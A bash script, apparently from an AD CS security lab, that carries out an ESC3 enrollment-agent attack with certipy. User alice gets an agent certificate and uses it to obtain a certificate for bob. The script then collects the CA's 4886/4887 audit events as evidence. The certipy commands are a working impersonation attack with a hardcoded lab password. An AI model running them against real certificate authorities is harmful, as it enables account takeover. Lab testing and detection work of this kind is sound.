#!/usr/bin/env bash
# r1-item9b.sh - item 9 on the esc-full baseline (new passwords): alice enrolls
# an ESC3 agent certificate and requests bob's certificate with it, then the
# 4886/4887 pair is dumped with Requester, Subject and Attributes.
set -uo pipefail
cd "$(dirname "$0")/.."
EV=/opt/adcs-lab/evidence/05-retests/r1
mkdir -p "$EV"
{
  echo "########## item 9 ESC3 on esc-full $(date -u +%d/%m/%Y\ %H:%M:%S) UTC ##########"
  echo "---------- 1. alice requests the ESC3-Agent certificate ----------"
  ./w3b12/kali.sh 'cd /tmp && rm -f agent2.pfx bob-esc3b.pfx; certipy req -u alice@lab.local -p "P@ssw0rd-alice" -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ca LAB-CA01-CA -template ESC3-Agent -out agent2 2>&1 | tail -8'
  echo "---------- 2. alice uses the agent cert on behalf of LAB\\bob ----------"
  ./w3b12/kali.sh 'cd /tmp && certipy req -u alice@lab.local -p "P@ssw0rd-alice" -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ca LAB-CA01-CA -template User -pfx agent2.pfx -on-behalf-of "LAB\\bob" -out bob-esc3b 2>&1 | tail -10'
  echo "---------- 3. issued certificate ----------"
  ./w3b12/kali.sh 'cd /tmp && openssl pkcs12 -in bob-esc3b.pfx -nokeys -passin pass: 2>/dev/null | openssl x509 -noout -subject -issuer -serial; openssl pkcs12 -in bob-esc3b.pfx -nokeys -passin pass: 2>/dev/null | openssl x509 -noout -text | grep -A2 "Subject Alternative Name" | tr -d " "'
  echo "---------- 4. 4886/4887 ----------"
  ./w3b12/prun.sh ESC-CA01 w3b12/ps/w3b12-40-ca01-4886-4887.ps1 r1-item9b-4886 -Tag item9b -Last 3
} 2>&1 | tr -d '\r' | tee "$EV/52-item9-esc3-full.txt" | tail -45
